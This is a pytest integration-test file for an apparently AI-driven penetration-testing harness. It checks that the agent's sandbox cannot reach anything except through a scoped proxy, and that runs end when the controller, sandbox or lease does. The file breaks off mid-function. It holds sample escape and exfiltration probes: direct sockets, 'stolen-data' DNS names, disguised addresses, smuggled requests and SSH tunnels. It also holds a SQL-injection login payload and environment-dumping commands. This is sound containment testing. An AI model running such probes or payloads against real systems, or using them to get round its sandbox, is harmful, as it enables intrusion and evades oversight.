# SPDX-License-Identifier: MIT
# Copyright (c) 2026 Tuan Anh Tran
"""M2's "done when", against the real lab. It replaces a lab that is already up, and removes it at the end."""

import base64
import ctypes
import hashlib
import json
import os
import signal
import subprocess
import sys
import threading
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest
from findings import APP, FALSE, REAL, SQL, ask, body, finding, login

from red_totems import agent, controller, lab, labnet, signing
from red_totems.audit import read_chain
from red_totems.containers import LABEL, docker, remove
from red_totems.errors import Refused
from red_totems.lease import LIMIT_SECONDS
from red_totems.models import Action, Reply
from red_totems.models.scripted import Scripted

pytestmark = pytest.mark.docker

EXAMPLE = Path(__file__).parents[1] / "examples" / "lab.example.json"
TRAFFIC = "while :; do curl -s -m 2 -o /dev/null http://app.lab/; sleep 0.05; done"
# A group of its own, so that `stop` reaches the controller and not pytest. Not `APART`: that also takes the console away, and on
# Windows a stop signal only reaches a program on the same console.
GROUP = {"creationflags": subprocess.CREATE_NEW_PROCESS_GROUP} if sys.platform == "win32" else {"start_new_session": True}
HANGS = 300  # seconds after which something is taken to hang. How long it may take is never judged by this.


class Lab:
    def __init__(self, folder):
        self.folder, self.home, self.count, self.latest = folder, folder / "home", 0, None
        self.trust = signing.TrustStore(self.home / "trust")
        for name in ("approver", "operator"):
            fingerprint = signing.generate(folder / name, "")
            self.trust.add(signing.load_public(folder / f"{name}.pub"), name, fingerprint)

    def manifest(self, seconds=3600, change=lambda content: None):
        """The lab example, signed, and valid for this many more seconds."""
        now = datetime.now(timezone.utc)
        content = json.loads(EXAMPLE.read_text(encoding="utf-8"))
        content["approver"]["key_id"] = signing.key_id(signing.load_public(self.folder / "approver.pub"))
        content["valid"] = {"from": f"{now - timedelta(hours=1):%Y-%m-%dT%H:%M:%SZ}",
                            "until": f"{now + timedelta(seconds=seconds):%Y-%m-%dT%H:%M:%SZ}"}
        content["limits"]["requests_per_second"] = 20
        change(content)
        self.count += 1
        path = self.folder / f"engagement-{self.count}.json"
        path.write_text(json.dumps(content), encoding="utf-8")
        signing.sign_manifest(path, path.read_bytes(), signing.load_private(self.folder / "approver.key"))
        return path

    def start(self, command, **valid):
        """`red-totems run` in a process of its own. Its folder is the only one in `runs-<n>`."""
        return self.start_with("run", command, **valid)

    def start_with(self, what, *arguments, environment=None, keeps_runs=True, **valid):
        if self.latest and self.latest.poll() is None:  # a test that failed has left it behind
            self.latest.kill()
            remove(f"{LABEL}=run")
        path = self.manifest(**valid)
        runs = self.folder / f"runs-{self.count}"
        # The interpreter itself: on Windows a virtual environment's python.exe only starts another process.
        python = getattr(sys, "_base_executable", None) or sys.executable
        process = subprocess.Popen(
            [python, "-X", "utf8", "-m", "red_totems", what, str(path), "--key", str(self.folder / "operator.key"),
             *(["--runs", str(runs)] if keeps_runs else []), *arguments], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, **GROUP,
            env={**os.environ, **(environment or {}), "RED_TOTEMS_HOME": str(self.home), "PYTHONPATH": os.pathsep.join(filter(None, sys.path))})
        process.runs, self.latest = runs, process
        return process

    def finish(self, process):
        output = process.communicate(timeout=HANGS)[0].decode("utf-8", "replace")
        print(output)
        [folder] = process.runs.iterdir()
        return output, folder

    def log(self, folder):
        read_chain(folder)
        return [json.loads(line) for line in (folder / "audit.jsonl").read_text(encoding="ascii").splitlines()]

    def tool(self, *arguments):
        """Another command of `red-totems`, until it is done."""
        python = getattr(sys, "_base_executable", None) or sys.executable
        return subprocess.run([python, "-X", "utf8", "-m", "red_totems", *arguments], capture_output=True, timeout=HANGS, env={
            **os.environ, "RED_TOTEMS_HOME": str(self.home), "PYTHONPATH": os.pathsep.join(filter(None, sys.path))})

    def head(self, folder):
        return read_chain(folder).head

    def signer(self, folder):
        found = signing.verify_seal(folder, read_chain(folder), self.trust)
        return found and found.name


@pytest.fixture(scope="module")
def lab_up(tmp_path_factory):
    made = Lab(tmp_path_factory.mktemp("engagement"))
    remove(f"{LABEL}=run")
    lab.up(made.home / "lab")
    yield made
    remove(f"{LABEL}=run")
    lab.down(made.home / "lab")


# A command that stands still until the test has seen what it wants to see from outside. A machine that is busy may take its time.
# It gives up in the end, so that a broken test ends too; what the test does from then on finds no sandbox.
HOLD = "touch /tmp/held; n=0; until [ -e /tmp/go ] || [ $n -ge 2000 ]; do sleep 0.1; n=$((n + 1)); done; "


def wait_until(ready, seconds=60, what="it did not happen"):
    deadline = time.monotonic() + seconds
    while not (found := ready()):
        assert time.monotonic() < deadline, what
        time.sleep(0.2)
    return found


def is_held():
    return subprocess.run(["docker", "exec", *running("sandbox")[:1], "test", "-e", "/tmp/held"], capture_output=True).returncode == 0


def held(process):
    """The sandbox, once its command stands still at `HOLD`."""
    def ready():
        assert process.poll() is None, "the run has ended before"
        return is_held()
    wait_until(ready)
    [name] = running("sandbox")
    return name


def let_go(sandbox):
    docker("exec", sandbox, "touch", "/tmp/go")


def logged_so_far(process):
    """The entries of a run that is still going on. Its last line may be half written."""
    [folder] = process.runs.iterdir()
    return [json.loads(line) for line in (folder / "audit.jsonl").read_text(encoding="ascii").splitlines(keepends=True) if line.endswith("\n")]


def app_clock():
    """The app's own clock, which also stamps its log: no difference between clocks enters the measurements."""
    return float(docker("exec", "red-totems-lab-app", "python", "-c", "import time; print(time.time())"))


def app_requests(since=0.0):
    return [entry for entry in lab.contacts("app", "request") if entry["time"] >= since]


def wait_for_traffic(since, process=None, count=10):
    deadline = time.monotonic() + 60
    while len(app_requests(since)) < count:
        assert time.monotonic() < deadline and (process is None or process.poll() is None), "no traffic"
        time.sleep(0.2)


# --- nothing leaves except through the proxy ----------------------------------------------------

PROBE = r"""
import json, socket, subprocess, sys
CANARY, APP, DNS, PROXY = (json.loads(part) for part in sys.argv[1:5])
found = {}

def attempt(name, action):
    try:
        found[name] = repr(action())
    except OSError as error:
        found[name] = "failed: " + type(error).__name__ + " " + str(error.errno)

def connect(address, port, kind=socket.SOCK_STREAM):
    family = socket.AF_INET6 if ":" in address else socket.AF_INET
    with socket.socket(family, kind) as sock:
        sock.settimeout(2)
        sock.connect((address, port))
        sock.sendall(b"GET / HTTP/1.0\r\n\r\n")
        return "SENT"

def query(name, server):
    family = socket.AF_INET6 if ":" in server else socket.AF_INET
    with socket.socket(family, socket.SOCK_DGRAM) as sock:
        sock.settimeout(4)
        labels = b"".join(bytes([len(part)]) + part.encode() for part in name.split("."))
        sock.sendto(b"\x12\x34\x01\0\0\x01\0\0\0\0\0\0" + labels + b"\0\0\x01\0\x01", (server, 53))
        answer = sock.recv(512)
        if not answer[6] and not answer[7]:
            raise OSError(answer[3] & 15, "no records")
        return answer

for address in CANARY + APP:
    for port in (80, 443, 53, 8080):
        attempt(f"tcp {address} {port}", lambda: connect(address, port))
    for port in (53, 443, 9999):
        attempt(f"udp {address} {port}", lambda: connect(address, port, socket.SOCK_DGRAM))
for address in PROXY + ["169.254.169.254", "192.0.2.1"]:
    attempt(f"tcp {address} 8080", lambda: connect(address, 8080))
for server in ["127.0.0.11"] + DNS:
    for name in ("canary.lab", "app.lab", "stolen-data.canary.lab"):
        attempt(f"dns {name} {server}", lambda: query(name, server))
attempt("getaddrinfo", lambda: socket.getaddrinfo("canary.lab", 80))
attempt("raw socket", lambda: socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP))

if len(sys.argv) > 5:
    def curl(name, *arguments):
        done = subprocess.run(["curl", "-sS", "-m", "10", "-w", " %{http_code}", *arguments], capture_output=True, text=True)
        found["proxy " + name] = done.stdout[-200:] + done.stderr[-200:]
    v4, v6 = CANARY
    curl("in scope", "http://app.lab/api/notes/2")
    curl("in scope over TLS", "https://app.lab/api/notes/2")
    curl("in scope over IPv6", "https://v6.lab/api/notes/2")
    curl("canary by name", "http://canary.lab/")
    curl("canary by name over TLS", "https://canary.lab/")
    curl("canary by address", f"http://{v4}/")
    curl("canary by address over TLS", "-k", f"https://{v4}/")
    curl("canary by IPv6 address", f"http://[{v6}]/")
    curl("canary on another port", "http://canary.lab:8080/")
    curl("canary by a disguised address", f"http://{int.from_bytes(socket.inet_aton(v4), 'big')}/")
    curl("tunnel to the canary", "-p", "telnet://canary.lab:8080")
    curl("redirect", "-L", "http://app.lab/go?to=http://canary.lab/")
    curl("redirect over TLS", "-L", f"https://app.lab/go?to=https://{v4}/")
    curl("host header", "-H", "Host: canary.lab", "http://app.lab/")
    curl("port out of scope", "http://app.lab:8080/")
    curl("denied path", "http://app.lab/payment/refund")
    curl("method in a header", "-X", "POST", "-H", "X-HTTP-Method-Override: DELETE", "http://app.lab/api/notes/2")
    hidden = "DELETE /payment/refund HTTP/1.1\r\nHost: app.lab\r\n\r\n"
    curl("request hidden in a GET", "-X", "GET", "--data-binary", hidden, "http://app.lab/")
    curl("request hidden in chunks", "-H", "Transfer-Encoding: chunked", "--data-binary", hidden, "http://app.lab/")
    curl("name with data in it", "http://stolen-data.attacker.test/")
    curl("canary next to the app", "http://mixed.lab/")
    for number in range(8):
        curl(f"rebinding {number}", "http://rebind.lab/")
    curl("the proxy itself", f"http://{PROXY[0]}:8080/")
    curl("mitmproxy's own page", "http://mitm.it/")
print("RESULT" + json.dumps(found))
"""


def probe(*more):
    arguments = [json.dumps(list(part)) for part in (labnet.CANARY, labnet.APP, labnet.DNS, labnet.PROXY)] + list(more)
    code = base64.b64encode(PROBE.encode()).decode()
    return f"echo {code} | base64 -d > /tmp/probe.py; python /tmp/probe.py " + " ".join(f"'{part}'" for part in arguments)


def results(output):
    lines = [line.removeprefix("  | ") for line in output.splitlines()]
    return json.loads(next(line for line in lines if line.startswith("RESULT"))[len("RESULT"):])


def test_nothing_leaves_the_sandbox_except_through_the_proxy(lab_up):
    before = app_clock()
    output, folder = lab_up.finish(lab_up.start(probe("and through the proxy")))
    found = results(output)
    direct = {name: result for name, result in found.items() if not name.startswith("proxy ")}
    assert len(direct) > 40 and {name for name, result in direct.items() if not result.startswith("failed")} == set()

    through = {name.removeprefix("proxy "): result for name, result in found.items() if name.startswith("proxy ")}
    allowed = {"in scope", "in scope over TLS", "in scope over IPv6", "canary next to the app", "request hidden in chunks"}
    rebinding = {name: result for name, result in through.items() if name.startswith("rebinding")}
    for name, result in through.items():
        if name in allowed:
            assert result.endswith(" 200"), (name, result)
        elif name not in rebinding:
            # curl shows no more than the status when a tunnel is refused.
            assert "refused by the harness" in result or "CONNECT" in result and "403" in result, (name, result)
    # Every second answer names the canary. Those are refused; none is followed.
    assert sum(result.endswith(" 200") for result in rebinding.values()) == 4
    assert sum("address_out_of_scope" in result for result in rebinding.values()) == 4

    assert lab.contacts("canary") == []
    requests = app_requests(before)
    logged = [entry["data"] for entry in lab_up.log(folder) if entry["event"] == "request"]
    tunnels = {(entry["data"]["host"], entry["data"]["port"], entry["data"]["reason"])
               for entry in lab_up.log(folder) if entry["event"] == "tunnel"}
    assert tunnels == {(host, port, "host_out_of_scope") for host, port in (
        ("canary.lab", 443), ("canary.lab", 8080), (labnet.CANARY[0], 443))}
    assert requests and all(entry["engagement"] == ["LAB-001"] for entry in requests)
    assert len(requests) == sum(entry["allowed"] for entry in logged)
    assert {entry["method"] for entry in requests} <= {"GET", "POST"} and "/payment/refund" not in {entry["path"] for entry in requests}
    # The name server heard only the names in scope, all from the proxy.
    names = {entry["name"] for entry in lab.contacts("dns", "query") if entry["time"] >= before}
    assert names == {"app.lab", "v6.lab", "mixed.lab", "rebind.lab"}
    assert lab_up.signer(folder) == "operator"


def test_control_the_same_probe_reaches_the_canary_from_the_labs_network(lab_up):
    """Without this, 0 contacts could just mean that the canary does not notice anything."""
    assert lab.contacts("canary") == []
    try:
        output = docker("run", "--rm", "--network", lab.NETWORK, "--dns", labnet.DNS[0], "--entrypoint", "sh",
                        lab.image("sandbox"), "-c", probe(), timeout=HANGS)
        contacts = {(entry["event"], entry["port"], ":" in entry["peer"].removeprefix("::ffff:"))
                    for entry in lab.contacts("canary", "connection", "datagram")}
        assert {("connection", port, v6) for port in (53, 80, 443, 8080) for v6 in (False, True)} <= contacts
        assert {("datagram", port, v6) for port in (53, 443, 9999) for v6 in (False, True)} <= contacts
        assert not results(output)["dns stolen-data.canary.lab 127.0.0.11"].startswith("b'")
        assert "stolen-data.canary.lab" in {entry["name"] for entry in lab.contacts("dns", "query")}
    finally:
        lab.up(lab_up.home / "lab")  # the canary counts from zero again


TUNNELS = r"""
import os, socket, time
host, port = os.environ["http_proxy"].removeprefix("http://").split(":")

def send(*parts):
    sock = socket.create_connection((host, int(port)), timeout=2)
    for part in parts:
        try:
            sock.sendall(part)
            print("ANSWER", sock.recv(1000)[:12])
        except OSError as error:
            print("ANSWER", type(error).__name__)
    return sock

connect = "CONNECT {0} HTTP/1.1\r\nHost: {0}\r\n\r\n"
send(connect.format("canary.lab:8080").encode(), b"SSH-2.0-x\r\n").close()
send(connect.format("app.lab:80").encode(), b"SSH-2.0-x\r\n").close()
send(b"POST http://app.lab/login HTTP/1.1\r\nHost: app.lab\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nx\r\n0\r\nX-Sum: 1\r\n\r\n").close()
time.sleep(1)
still_open = send(connect.format("app.lab:443").encode())
print("DONE", flush=True)
os.fork() or time.sleep(60)  # the last tunnel is still open when the run ends
"""


def test_a_tunnel_without_a_request_is_logged(lab_up):
    code = base64.b64encode(TUNNELS.encode()).decode()
    command = f"echo {code} | base64 -d > /tmp/t.py; python /tmp/t.py > /tmp/out; {HOLD} cat /tmp/out"
    process = lab_up.start(command)
    sandbox = held(process)
    wait_until(lambda: sum(entry["actor"] == "proxy" for entry in logged_so_far(process)) >= 4)
    let_go(sandbox)
    output, folder = lab_up.finish(process)
    assert "ANSWER b'HTTP/1.1 403" in output and "DONE" in output
    logged = [(entry["event"], entry["data"]) for entry in lab_up.log(folder) if entry["actor"] == "proxy"][1:]
    assert [(event, data.get("host"), data.get("port"), data.get("reason")) for event, data in logged[:3]] == [
        ("tunnel", "canary.lab", 8080, "host_out_of_scope"), ("tunnel", "app.lab", 80, "no_request"),
        ("request", "app.lab", 80, "not_finished")]
    assert not any(data["allowed"] for _, data in logged[:3])
    assert logged[3:] == [("proxy_ended", {"not_logged": 1})]
    assert lab.contacts("canary") == [] and lab_up.signer(folder) == "operator"


def test_the_containers_have_no_rights_and_no_secrets(lab_up):
    process = lab_up.start("grep -E 'Cap(Eff|Bnd)|NoNewPrivs' /proc/self/status; id -u; touch /x 2>&1; env; ls -R /ca; " + HOLD)
    try:
        sandbox, names = held(process), running("")
        assert len(names) == 2
        for name in names:
            found = json.loads(docker("inspect", name))[0]
            host = found["HostConfig"]
            assert host["CapDrop"] == ["ALL"] and not host["Privileged"] and host["ReadonlyRootfs"], name
            # The sandbox's own process is another user than the commands in it.
            assert not found["NetworkSettings"]["Ports"] and found["Config"]["User"] == ("65533:65533" if name.endswith("sandbox") else "65532:65532"), name
            assert all(not mount["RW"] and "docker.sock" not in mount["Source"] for mount in found["Mounts"]), name
        found = json.loads(docker("inspect", sandbox))[0]
        assert found["Mounts"] == [] and set(found["HostConfig"]["Tmpfs"]) == {"/tmp", "/ca"} and len(found["NetworkSettings"]["Networks"]) == 1
    finally:
        for name in running("sandbox"):
            let_go(name)
        output, _ = lab_up.finish(process)
    assert output.count("0000000000000000") == 2 and "NoNewPrivs:\t1" in output and "  | 65532\n" in output.replace("\r\n", "\n")
    assert "Read-only file system" in output and "PRIVATE KEY" not in output


# --- the agent, with a script in place of a model --------------------------------------------------


def shell(command):
    return {"tool": "shell", "arguments": {"command": command}}


LOGIN = "curl -s http://app.lab/login --data-urlencode \"name=admin' --\" -d password=x"
SCRIPT = [
    shell("curl -s http://app.lab/"), shell(LOGIN), {"tool": "note", "arguments": {"text": "the login form can be injected"}},
    shell("curl -s -m 5 http://canary.lab/; curl -s -m 5 --noproxy '*' http://198.18.77.66/; curl -sL -m 5 'http://app.lab/go?to=http://canary.lab/'"),
    shell("env; cat /proc/1/environ | tr '\\0' '\\n'; " + HOLD),
    {"tool": "report_finding", "arguments": SQL},
    {"text": "nothing left to try"}]
MODEL_KEY = "sk-ant-lab-test-5d1f0c"


def test_a_scripted_model_completes_a_run_and_its_key_is_nowhere(lab_up):
    script = lab_up.folder / "script.json"
    script.write_text(json.dumps(SCRIPT), encoding="utf-8")
    started = app_clock()
    process = lab_up.start_with("agent", "--model", f"script:{script}",
                                environment={"ANTHROPIC_API_KEY": MODEL_KEY, "ANTHROPIC_AUTH_TOKEN": MODEL_KEY})
    seen, released = {}, False
    while process.poll() is None:
        for name in docker("ps", "--all", "--filter", f"label={LABEL}=run", "--format", "{{.Names}}").split():
            try:
                seen[name] = docker("inspect", name) + docker("logs", name)
            except Refused:
                pass  # it is gone
        if not released and len(seen) == 2 and is_held():
            let_go(*running("sandbox"))
            released = True  # once: from now on the sandbox can be removed at any moment, also in the middle of a command
        time.sleep(0.3)
    output, folder = lab_up.finish(process)
    assert process.returncode == 0 and "ended: finished" in output and "1 unverified findings" in output
    assert len(seen) == 2 and MODEL_KEY not in output + "".join(seen.values())
    files = {path.name: path.read_bytes() for path in folder.rglob("*") if path.is_file()}
    assert {"audit.jsonl", "transcript.jsonl", "findings.jsonl"} < set(files)
    assert not any(MODEL_KEY.encode() in content for content in files.values())

    transcript = [json.loads(line) for line in files["transcript.jsonl"].splitlines()]
    results = [entry["text"] for entry in transcript if entry["kind"] == "result"]
    assert "<h1>Notes</h1>" in results[0] and "welcome admin (admin)" in results[1] and "http_proxy=" in results[4]
    assert "canary\n" not in results[3] and "host_out_of_scope" in results[3]
    assert json.loads(files["findings.jsonl"])["status"] == "unverified"
    events = lab_up.log(folder)
    assert [event["event"] for event in events].count("model_asked") == len(SCRIPT)
    ended = next(event["data"] for event in events if event["event"] == "agent_ended")
    assert ended["transcript_sha256"] == hashlib.sha256(files["transcript.jsonl"]).hexdigest()
    allowed = [event for event in events if event["event"] == "request" and event["data"]["allowed"]]
    assert len(allowed) == len(app_requests(started)) == 3
    assert lab_up.signer(folder) == "operator" and lab.contacts("canary") == [] and running("") == []


def test_a_command_that_never_ends_does_not_hold_up_the_agent(lab_up, in_process, monkeypatch, capsys):
    """The second one gets away from `timeout` and keeps the output open."""
    monkeypatch.setattr(agent, "COMMAND_SECONDS", 2)
    script = lab_up.folder / "slow.json"
    script.write_text(json.dumps([shell("sleep 100"), shell("setsid sleep 100 & sleep 100"), shell("echo still here")]), encoding="utf-8")
    started = time.monotonic()
    code, folder = in_process("--model", f"script:{script}", what="agent")
    assert code == 0 and "ended: finished" in capsys.readouterr().out and time.monotonic() - started < 60
    results = [entry["text"] for line in (folder / "transcript.jsonl").read_text().splitlines()
               if (entry := json.loads(line))["kind"] == "result"]
    assert "took too long" in results[0] and "still here" in results[2]


# --- findings are repeated without a model --------------------------------------------------------


def over(host, given):
    return json.loads(json.dumps(given).replace(APP, host))


REPORTED = [
    *REAL, over("https://app.lab", SQL), over("https://v6.lab", SQL), FALSE,
    finding("Made up", 89, [login("'")], [body("root:x:0:0")], [login("a")]),
    # None of these may reach anything that the manifest does not allow, whatever the finding says.
    finding("Out of scope", 89, [ask("http://canary.lab/?x=%27")], [body("canary")], [ask("http://canary.lab/?x=1")]),
    finding("Out of scope over TLS", 89, [ask("https://canary.lab/?x=%27")], [body("canary")], [ask("https://canary.lab/?x=1")]),
    finding("Another host by redirect", 89, [ask("/go?to=http://canary.lab/")], [body("canary")], [ask("/go?to=/")]),
    finding("Denied path", 89, [ask("/payment/refund?x=%27", "POST", "a=1")], [body("refunded")], [ask("/payment/refund?x=1", "POST", "a=1")]),
    finding("Denied change", 89, [ask("/api/notes/2", "DELETE")], [body("no such note")], [ask("/api/notes/3", "DELETE")]),
    # The control is what the proxy refuses. That must not pass for a comparison that failed as it should.
    finding("Refused control", 89, [ask("/search")], [body("Results for")], [ask("/payment")]),
    # True as described, but no sign of what they claim.
    finding("An echo", 89, [ask("/search?q=xyz")], [body("Results for xyz")], [ask("/search?q=rice")]),
    finding("A word in the page", 79, [ask("/search?q=xyz")], [body("<p>Results for xyz</p>")], [ask("/search?q=rice")]),
]
VERDICTS = [
    "confirmed own_condition", "confirmed own_markup", "confirmed own_address", "unverified access_not_shown",
    *["confirmed own_condition"] * 2, "not_reproduced control_passed",
    "not_reproduced not_shown", *["unverified refused"] * 2, "not_reproduced not_shown", *["unverified refused"] * 3,
    "unverified no_sql", "unverified no_markup"]


def test_findings_are_repeated_without_a_model_and_reported(lab_up):
    script = lab_up.folder / "findings.json"
    script.write_text(json.dumps([{"tool": "report_finding", "arguments": one} for one in REPORTED]), encoding="utf-8")
    output, source = lab_up.finish(lab_up.start_with("agent", "--model", f"script:{script}"))
    assert f"{len(REPORTED)} unverified findings" in output

    for _ in range(2):  # a true finding is confirmed again, by another run
        started = app_clock()
        process = lab_up.start_with("replay", str(source))
        output, folder = lab_up.finish(process)
        assert process.returncode == 0 and "ended: finished" in output and "may change data: finding 1, POST http://app.lab/login" in output
        results = json.loads((folder / "results.json").read_text())["results"]
        assert [f"{one['status']} {one['reason']}" for one in results] == VERDICTS
        assert [one["detail"] for one in results if one["reason"] == "refused"] == [
            "host_out_of_scope", "host_out_of_scope", "path_denied", "state_change_not_allowed", "path_denied"]
        requests, events = app_requests(started), lab_up.log(folder)
        assert len(requests) == sum(event["event"] == "request" and event["data"]["allowed"] for event in events) == 63  # counted by hand from the verdicts
        assert all(entry["engagement"] == ["LAB-001"] for entry in requests) and {entry["method"] for entry in requests} == {"GET", "POST"}
        assert lab_up.signer(folder) == "operator" and lab.contacts("canary") == [] and running("") == []

    done = lab_up.tool("report", str(folder))
    assert done.returncode == 0, done.stderr
    for name in ("report.vi.md", "report.en.md", "report.json"):
        text = (folder / name).read_text(encoding="utf-8")
        assert "SQL injection in the login form" in text and "welcome admin" not in text and "lab-only" not in text


# --- the end of the controller is the end of the traffic ------------------------------------------


def suspend(process):
    if sys.platform == "win32":
        assert ctypes.windll.ntdll.NtSuspendProcess(int(process._handle)) == 0
    else:
        process.send_signal(signal.SIGSTOP)


def resume(process):
    if sys.platform == "win32":
        assert ctypes.windll.ntdll.NtResumeProcess(int(process._handle)) == 0
    else:
        process.send_signal(signal.SIGCONT)


def stop(process):
    process.send_signal(signal.CTRL_BREAK_EVENT if sys.platform == "win32" else signal.SIGINT)


def assert_traffic_ends(since):
    """No request reaches the app later than 6 s after `since`, although something in the sandbox keeps trying."""
    time.sleep(LIMIT_SECONDS + 3)
    last = max(entry["time"] for entry in app_requests()) - since
    print(f"last request {last:.2f} s after the controller was hit")
    assert last <= LIMIT_SECONDS
    return last


def running(kind):
    return [name for name in docker("ps", "--filter", f"label={LABEL}=run", "--format", "{{.Names}}").split() if name.endswith(kind)]


@pytest.mark.parametrize("hit", [suspend, subprocess.Popen.kill], ids=["paused", "killed"])
def test_traffic_ends_when_the_controller_is(lab_up, hit):
    started = app_clock()
    process = lab_up.start(TRAFFIC)
    try:
        wait_for_traffic(started, process)
        since = app_clock()
        hit(process)
        assert_traffic_ends(since)
        assert running("proxy") == []
        [sandbox] = running("sandbox")  # still there and still trying, but there is no way out
        assert "failed" in docker("exec", sandbox, "sh", "-c", "curl -s -m 3 http://app.lab/ || echo failed")
        if hit is suspend:
            resume(process)
            output, folder = lab_up.finish(process)
            assert "ended: proxy_stopped" in output and lab_up.signer(folder) == "operator"
            assert running("") == []
        else:
            process.wait(10)
            [folder] = process.runs.iterdir()
            assert lab_up.log(folder) and lab_up.signer(folder) is None  # intact, and visibly never finished
    finally:
        process.kill()
        remove(f"{LABEL}=run")


def test_traffic_ends_when_the_operator_stops_the_run(lab_up):
    started = app_clock()
    process = lab_up.start(TRAFFIC)
    try:
        wait_for_traffic(started, process)
        since = app_clock()
        stop(process)
        assert_traffic_ends(since)
        output, folder = lab_up.finish(process)
        assert "ended: stopped_by_operator" in output and lab_up.signer(folder) == "operator"
        assert f"final hash {read_chain(folder).head}" in output
        assert running("") == [] and list(folder.iterdir()) and not (folder / "shared").exists()
    finally:
        process.kill()
        remove(f"{LABEL}=run")


def take_away(name):
    docker("rm", "--force", name)


def sandbox_of(process):
    """The sandbox, once a command has started in it."""
    deadline = time.monotonic() + 60
    while not any('"command_started"' in log.read_text(encoding="ascii") for log in process.runs.glob("*/audit.jsonl")):
        assert time.monotonic() < deadline and process.poll() is None
        time.sleep(0.1)
    [name] = running("sandbox")
    return name


def assert_it_ended_without_its_sandbox(lab_up, process, output, folder):
    entries = lab_up.log(folder)
    assert process.returncode == 1 and "ended: sandbox_stopped" in output and entries[-1]["data"] == {"reason": "sandbox_stopped"}
    assert lab_up.signer(folder) == "operator" and running("") == [] and "problem" not in output
    return [entry["event"] for entry in entries]


@pytest.mark.parametrize("end", [take_away, lambda name: docker("kill", name), lambda name: docker("stop", "--time", "0", name)],
                         ids=["removed", "killed", "stopped"])
def test_a_run_ends_with_its_sandbox(lab_up, end):
    started = app_clock()
    process = lab_up.start(TRAFFIC)
    try:
        wait_for_traffic(started, process)
        end(sandbox_of(process))
        since = app_clock()  # Docker may take its time to end it, but then nothing follows
        output, folder = lab_up.finish(process)
        assert_it_ended_without_its_sandbox(lab_up, process, output, folder)
        assert max(entry["time"] for entry in app_requests()) - since < 1
    finally:
        process.kill()
        remove(f"{LABEL}=run")


def test_an_agent_ends_with_its_sandbox_and_the_model_is_not_asked_again(lab_up):
    script = lab_up.folder / "gone.json"
    script.write_text(json.dumps([shell("sleep 60"), *[shell("echo and on")] * 5]), encoding="utf-8")
    process = lab_up.start_with("agent", "--model", f"script:{script}")
    take_away(sandbox_of(process))
    output, folder = lab_up.finish(process)
    events = assert_it_ended_without_its_sandbox(lab_up, process, output, folder)
    assert events.count("model_asked") == 1 and events[-3:] == ["command_ended", "agent_ended", "run_ended"]


def test_a_sandbox_that_ends_while_the_model_thinks_ends_the_run(lab_up, in_process, monkeypatch, capsys):
    """No command is running then, so only the watch on the container can notice."""
    asked, cancelled = [], threading.Event()

    def ask(self, *given):
        take_away(running("sandbox")[0])
        asked.append(time.monotonic())
        cancelled.wait(20)
        asked.append(time.monotonic())
        return Reply(Action("shell", {"command": "echo too late"}))
    monkeypatch.setattr(Scripted, "ask", ask)
    monkeypatch.setattr(Scripted, "cancel", lambda self: cancelled.set())
    script = lab_up.folder / "thinks.json"
    script.write_text(json.dumps([shell("echo")]), encoding="utf-8")
    code, folder = in_process("--model", f"script:{script}", what="agent")
    assert code == 1 and "ended: sandbox_stopped" in capsys.readouterr().out and cancelled.is_set() and asked[1] - asked[0] < 10
    assert "command_started" not in [entry["event"] for entry in lab_up.log(folder)] and lab_up.signer(folder) == "operator"


def test_a_sandbox_that_stands_still_ends_the_run_at_the_next_command(lab_up, in_process, monkeypatch, capsys):
    """It has not ended, so only the look at its state after a command can notice."""
    asked = []

    def ask(self, *given):
        asked.append(1)
        docker("pause", *running("sandbox"))
        return Reply(Action("shell", {"command": "echo and on"}))
    monkeypatch.setattr(Scripted, "ask", ask)
    script = lab_up.folder / "still.json"
    script.write_text(json.dumps([shell("echo")]), encoding="utf-8")
    code, folder = in_process("--model", f"script:{script}", what="agent")
    assert code == 1 and "ended: sandbox_stopped" in capsys.readouterr().out and asked == [1]
    assert lab_up.signer(folder) == "operator" and running("") == []


def test_a_replay_ends_with_its_sandbox(lab_up):
    script = lab_up.folder / "one.json"
    script.write_text(json.dumps([{"tool": "report_finding", "arguments": SQL}] * 3), encoding="utf-8")
    _, source = lab_up.finish(lab_up.start_with("agent", "--model", f"script:{script}"))
    process = lab_up.start_with("replay", str(source))
    take_away(sandbox_of(process))
    output, folder = lab_up.finish(process)
    events = assert_it_ended_without_its_sandbox(lab_up, process, output, folder)
    assert events.count("finding_replayed") == 3 and "0 confirmed" in output  # what was not repeated stays undecided
    assert json.loads((folder / "results.json").read_text())["results"][-1]["reason"] == "run_ended"


@pytest.mark.parametrize("code", [1, 137])
def test_a_command_that_only_says_so_does_not_end_the_run(lab_up, code):
    script = lab_up.folder / f"says-{code}.json"
    said = f"echo 'Error response from daemon: No such container: red-totems-0-sandbox' >&2; exit {code}"
    script.write_text(json.dumps([shell(said), shell("echo still here"), {"text": "done"}]), encoding="utf-8")
    process = lab_up.start_with("agent", "--model", f"script:{script}")
    output, folder = lab_up.finish(process)
    assert process.returncode == 0 and "ended: finished" in output
    assert [entry["data"]["exit_code"] for entry in lab_up.log(folder) if entry["event"] == "command_ended"] == [code, 0]


def test_traffic_ends_when_the_engagement_does(lab_up):
    started = app_clock()
    process = lab_up.start(TRAFFIC, seconds=20)
    output, folder = lab_up.finish(process)
    assert "ended: expired" in output and lab_up.signer(folder) == "operator"
    assert len(app_requests(started)) > 5
    assert max(entry["time"] for entry in app_requests()) - started < 21.5


@pytest.fixture
def in_process(lab_up):
    """Runs the controller inside this process, so that a test can break a part of it."""
    from red_totems.cli import main

    def execute(*arguments, what="run"):
        path = lab_up.manifest()
        runs = lab_up.folder / f"runs-{lab_up.count}"
        before = {name: signal.getsignal(getattr(signal, name)) for name in ("SIGINT", "SIGTERM", "SIGBREAK", "SIGHUP")
                  if hasattr(signal, name)}
        try:
            code = main([what, str(path), "--key", str(lab_up.folder / "operator.key"), "--runs", str(runs), *arguments])
        finally:
            for name, handler in before.items():
                signal.signal(getattr(signal, name), handler)
        return code, next(runs.iterdir())
    os.environ["RED_TOTEMS_HOME"] = str(lab_up.home)
    yield execute
    del os.environ["RED_TOTEMS_HOME"]
    remove(f"{LABEL}=run")


def test_the_lease_alone_is_enough_to_end_the_traffic(lab_up, in_process, monkeypatch, capsys):
    """The controller goes on answering the proxy; only the renewals stop."""
    renewed, last = [], 4

    class Stalling(controller.Lease):
        def renew(self):
            if len(renewed) < last:
                super().renew()
                renewed.append(app_clock() if len(renewed) == last - 1 else 0.0)
    monkeypatch.setattr(controller, "Lease", Stalling)
